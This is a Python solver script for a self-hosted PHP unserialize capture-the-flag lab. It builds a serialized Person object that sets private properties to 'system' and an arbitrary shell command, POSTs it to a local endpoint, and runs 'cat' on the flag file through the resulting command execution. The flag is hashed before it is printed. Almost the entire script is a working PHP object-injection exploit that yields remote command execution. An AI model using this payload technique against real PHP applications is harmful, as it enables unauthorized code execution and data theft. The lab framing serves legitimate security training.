#!/usr/bin/env python3
"""Solver for the synthetic self-hosted PHP unserialize lab (authorized lab only).

Builds a serialized Person object with private properties name/page and POSTs it
to the local lab endpoint. Prints only the flag SHA-256 by default (no plaintext
flag in repository output).
"""
from __future__ import annotations

import argparse
import hashlib
import html
import os
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path


def build_payload(command: str) -> str:
    prop_name = "\x00Person\x00name"
    prop_page = "\x00Person\x00page"
    return (
        'O:6:"Person":2:{'
        f's:{len(prop_name)}:"{prop_name}";s:6:"system";'
        f's:{len(prop_page)}:"{prop_page}";s:{len(command)}:"{command}";'
        '}'
    )


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--url", default="http://127.0.0.1:8081/")
    default_flag_path = str(Path.home() / "ctf-lab" / "challenges" / "php-unserialize-lab" / "flag.txt")
    ap.add_argument("--flag-path", default=os.environ.get("PHP_LAB_FLAG_PATH", default_flag_path))
    ap.add_argument("--expected-sha256", default="")
    ap.add_argument("--print-flag", action="store_true", help="debug only; never enable for tracked logs")
    args = ap.parse_args()

    command = f"cat {args.flag_path}"
    payload = build_payload(command)
    data = urllib.parse.urlencode({"person": payload}).encode("utf-8")
    req = urllib.request.Request(args.url, data=data, method="POST")
    with urllib.request.urlopen(req, timeout=10) as resp:
        body = resp.read().decode("utf-8", "replace")

    m = re.search(r"<pre>(.*?)</pre>", body, re.S | re.I)
    out = html.unescape(m.group(1)).strip() if m else ""
    fm = re.search(r"flag\{[^}]+\}", out)
    if not fm:
        print("NO_FLAG_IN_RESPONSE")
        print("response_excerpt:", out[:200].replace("\n", " "))
        return 1
    flag = fm.group(0)
    digest = hashlib.sha256(flag.encode("utf-8")).hexdigest()
    print(f"payload_sha256={hashlib.sha256(payload.encode()).hexdigest()}")
    print(f"flag_sha256={digest}")
    if args.expected_sha256:
        ok = digest == args.expected_sha256.lower()
        print(f"matches_expected={ok}")
        if not ok:
            return 1
    if args.print_flag:
        print(flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
